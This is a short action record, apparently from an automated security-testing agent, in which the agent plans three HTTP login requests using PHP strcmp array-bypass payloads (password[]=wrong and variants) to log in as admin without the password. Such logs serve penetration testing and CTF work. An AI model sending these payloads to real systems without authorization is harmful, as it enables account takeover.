# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 发送3组strcmp数组绕过payload验证NULL==0绕过

## Params

```json
{"@action":"tool_compose","human_readable_thought":"发送3组strcmp数组绕过payload验证NULL==0绕过","identifier":"strcmp_array_bypass_tests","next_movements":[{"id":"strcmp_array_bypass","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"strcmp_password_array\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 username=admin\u0026password[]=wrong 触发strcmp返回NULL绕过认证，预期响应偏离基线3173\",\"depends_on\":[]},{\"call_id\":\"strcmp_password_empty_array\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 username=admin\u0026password[]= 空数组变体，预期观察是否同样触发NULL返回\",\"depends_on\":[]},{\"call_id\":\"strcmp_password_index_array\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试 username=admin\u0026password[0]=wrong 索引数组变体\",\"depends_on\":[]}]"}
```

